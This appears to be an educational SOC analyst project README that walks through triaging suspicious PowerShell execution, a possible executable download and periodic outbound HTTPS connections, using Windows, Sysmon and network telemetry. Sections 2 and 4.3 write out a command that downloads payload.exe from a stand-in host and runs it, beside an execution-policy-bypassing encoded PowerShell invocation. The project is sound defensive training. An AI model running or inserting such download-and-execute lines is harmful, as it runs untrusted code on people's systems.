# Suspicious PowerShell Execution and Outbound HTTPS Investigation

## 1. Project Overview

This project demonstrates a SOC Analyst L1 investigation into suspicious PowerShell execution, potential executable downloads and recurring outbound HTTPS connections from a Windows endpoint.

The investigation focuses on identifying suspicious process behaviour, analysing PowerShell commands, correlating endpoint and network telemetry, and assessing potential data exfiltration.

## 2. Investigation Scenario

A Windows endpoint generates an alert involving the following network activity:

| Field | Observed Value |
|---|---|
| Internal IP | 192.168.1.25 |
| External IP | 185.199.108.153 |
| Destination Port | 443 |
| Protocol | TCP |
| Process | powershell.exe |
| Connection Frequency | Every 60 seconds |
| Connection Duration | 5 seconds |
| Data Sent | 25 MB over 10 minutes |

A suspicious PowerShell command is also identified:

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <BASE64>
```

Further analysis reveals a possible executable download:

```powershell
Invoke-WebRequest -Uri "http://suspicious-example.com/payload.exe" -OutFile "$env:TEMP\update.exe"

Start-Process "$env:TEMP\update.exe"
```

**Investigation note:** The example download URL uses HTTP, whereas the recurring network connection scenario uses HTTPS. These are separate indicators that must be investigated and correlated.

## 3. Investigation Objectives

1. Identify suspicious PowerShell execution.
2. Investigate recurring outbound HTTPS activity.
3. Identify the process responsible for network connections.
4. Investigate potential executable downloads.
5. Analyse Windows authentication and process activity.
6. Assess whether data exfiltration may have occurred.
7. Document investigation findings and escalation recommendations.

## 4. Investigation Methodology

### 4.1 Process Investigation

Identify and investigate:

- Process ID (PID).
- Parent Process ID (PPID).
- Process name.
- User account.
- Executable path.
- Command-line arguments.
- Process creation time.

**PowerShell command:**

```powershell
Get-CimInstance Win32_Process |
Where-Object {$_.Name -eq "powershell.exe"} |
Select-Object ProcessId, ParentProcessId, Name, ExecutablePath, CommandLine
```

**Identify established TCP connections:**

```powershell
Get-NetTCPConnection -State Established
```

Correlate the connection's `OwningProcess` value with the process ID.

### 4.2 PowerShell Command Analysis

Investigate the following parameters:

| Parameter | Function | Investigation Relevance |
|---|---|---|
| -NoProfile | Starts PowerShell without loading the user's profile | May avoid profile-based configuration |
| -ExecutionPolicy Bypass | Bypasses execution policy restrictions for the session | Can permit scripts that would otherwise be restricted |
| -EncodedCommand | Executes a Base64-encoded command | Can conceal command content from casual inspection |

These parameters are not proof of malicious activity. Their context, command contents and process behaviour must be investigated.

**Base64 decoding example:**

```powershell
$encoded = "V3JpdGUtT3V0cHV0ICJTb2MgQW5hbHlzdCBUZXN0Ig=="

[System.Text.Encoding]::Unicode.GetString(
    [System.Convert]::FromBase64String($encoded)
)
```

Expected output:

```powershell
Write-Output "Soc Analyst Test"
```

Base64 is an encoding method, not encryption. Inspect decoded commands without executing unknown payloads.

### 4.3 PowerShell Download Investigation

Example command:

```powershell
Invoke-WebRequest -Uri "http://suspicious-example.com/payload.exe" -OutFile "$env:TEMP\update.exe"

Start-Process "$env:TEMP\update.exe"
```

**Investigation points:**

- Identify the download URL.
- Determine the destination file path.
- Identify the process performing the download.
- Check whether the downloaded executable was launched.
- Identify the process responsible for launching it.
- Investigate its parent process and user context.
- Review associated network activity.

The TEMP directory is a legitimate location for temporary files. However, malware may also use it to stage downloaded executables and scripts.

A file stored in TEMP is not automatically malicious.

### 4.4 Network Investigation

Investigate:

- Internal and external IP addresses.
- Destination ports and protocols.
- DNS queries and resolved domains.
- Connection frequency.
- Connection duration.
- Outbound data volume.
- Firewall and proxy logs.
- Process-to-network connection correlation.

**Relevant Sysmon events:**

| Event ID | Description |
|---|---|
| 3 | Network connection |
| 22 | DNS query |

**Useful PowerShell commands:**

```powershell
Get-NetTCPConnection -State Established |
Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, OwningProcess
```

Identify PowerShell processes:

```powershell
Get-Process powershell
```

Review DNS cache:

```powershell
Get-DnsClientCache
```

Investigate DNS resolution:

```powershell
Resolve-DnsName suspicious-example.com
```

Repeated connections at regular intervals may indicate automated beaconing. However, legitimate applications and background services can also communicate periodically.

### 4.5 Windows Event Log Investigation

Correlate endpoint activity using Windows Security, PowerShell and Sysmon telemetry.

| Event ID | Log Source | Investigation Purpose |
|---|---|---|
| 4624 | Windows Security | Successful logon |
| 4625 | Windows Security | Failed logon |
| 4672 | Windows Security | Special privileges assigned |
| 4688 | Windows Security | Process creation |
| 4104 | PowerShell Operational | Script block logging |
| 1 | Sysmon | Process creation |
| 3 | Sysmon | Network connection |
| 22 | Sysmon | DNS query |

Event availability depends on the relevant auditing, PowerShell logging and Sysmon configuration.

Correlate timestamps, account identities, process IDs and network connections to build an investigation timeline.

### 4.6 Executable Investigation

Investigate the downloaded executable using:

- SHA256 hash.
- Digital signature.
- File metadata.
- Antivirus detections.
- Threat intelligence reputation.
- Process behaviour.
- Network activity.

**Calculate SHA256:**

```powershell
Get-FileHash "$env:TEMP\update.exe" -Algorithm SHA256
```

**Verify digital signature:**

```powershell
Get-AuthenticodeSignature "$env:TEMP\update.exe" |
Format-List Status, StatusMessage, SignerCertificate
```

A valid digital signature does not guarantee that a file is safe. Likewise, an unsigned file is not automatically malicious.

Unknown executables should be analysed in an isolated environment and never executed on a production endpoint.

### 4.7 Potential Data Exfiltration Investigation

Correlate:

- Confidential file access.
- Outbound HTTPS connections.
- Network flow records.
- Firewall and proxy logs.
- Transferred data volume.
- Connection duration.
- Destination IP and domain reputation.
- Process responsible for the connection.

Determine whether the outbound traffic represents normal application activity, suspicious communication or potential unauthorised data transfer.

HTTPS traffic alone does not establish data exfiltration. Evidence of actual transfer and its context are necessary.

## 5. Investigation Findings and Initial Assessment

The combination of the following indicators warrants further investigation:

- PowerShell execution with ExecutionPolicy Bypass.
- Base64-encoded command execution.
- Potential executable download.
- Execution of an executable from the TEMP directory.
- Repeated outbound HTTPS connections.
- Significant outbound data volume.

These indicators may be associated with malicious activity, but they do not independently establish malware infection, successful compromise or data exfiltration.

**Current assessment:** Suspicious activity requiring further investigation.

No confirmed malicious activity has been established through the educational scenario alone.

## 6. Recommended SOC L1 Actions

1. Preserve relevant endpoint and network logs.
2. Identify the responsible process and user account.
3. Examine process ancestry and command-line arguments.
4. Decode and inspect suspicious PowerShell commands.
5. Investigate the external destination and DNS activity.
6. Verify the downloaded executable using hashes and digital signatures.
7. Correlate Windows, Sysmon, firewall and proxy telemetry.
8. Assess potential unauthorised data transfer.
9. Escalate suspected compromise to SOC L2.
10. Coordinate containment through approved incident response procedures.

## 7. Investigation Timeline

The following is the proposed timeline for evidence collection and correlation.

| Stage | Activity | Evidence Required |
|---|---|---|
| 1 | Suspicious PowerShell execution | Process creation logs |
| 2 | Encoded command investigation | Decoded command contents |
| 3 | Executable download | URL and file metadata |
| 4 | Executable launch | Process ancestry and execution logs |
| 5 | Recurring outbound connections | Network and DNS logs |
| 6 | Potential data transfer | Firewall, proxy and flow records |
| 7 | Incident assessment | Correlated evidence and final report |

Actual timestamps and findings will be added after practical validation.

## 8. Project Progress

**Current Status:** Investigation methodology documented; practical validation pending.

### Learning Exercises Completed

- Windows authentication event correlation concepts.
- Brute-force investigation concepts.
- Privileged account investigation.
- PowerShell command-line analysis.
- Base64 decoding exercise.
- Executable download investigation concepts.
- Outbound HTTPS investigation concepts.
- Incident escalation and severity assessment.

### Pending Practical Validation

- Collect actual Windows process telemetry.
- Capture PowerShell logging events.
- Investigate real network connection records from the lab.
- Validate executable hashes and digital signatures.
- Correlate DNS, firewall and proxy evidence.
- Build a complete investigation timeline.
- Produce a final SOC investigation report.

## 9. Evidence To Collect

- [ ] PowerShell command-line evidence.
- [ ] Process ancestry screenshots.
- [ ] Windows Security event screenshots.
- [ ] PowerShell Operational event evidence.
- [ ] Sysmon Event ID 1 evidence.
- [ ] Sysmon Event ID 3 network evidence.
- [ ] Sysmon Event ID 22 DNS evidence.
- [ ] DNS investigation results.
- [ ] Network connection CSV.
- [ ] Executable SHA256 and signature results.
- [ ] Final investigation timeline.
- [ ] SOC incident report.

## 10. Skills Demonstrated

- Windows Event Log Analysis
- Windows Process Investigation
- PowerShell Investigation
- Base64 Command Analysis
- Network Traffic Analysis
- DNS Investigation
- SIEM Investigation Concepts
- Process Monitoring
- Threat Detection
- Incident Triage
- Incident Escalation
- Digital Forensics Fundamentals

## 11. Disclaimer

This project uses an educational investigation scenario.

The IP addresses, commands, connection statistics and observations are scenario inputs, not proof of a real security incident.

Practical findings, screenshots and investigation evidence will be added after lab validation.

No actual malware execution, system compromise or data exfiltration has been established through this scenario.
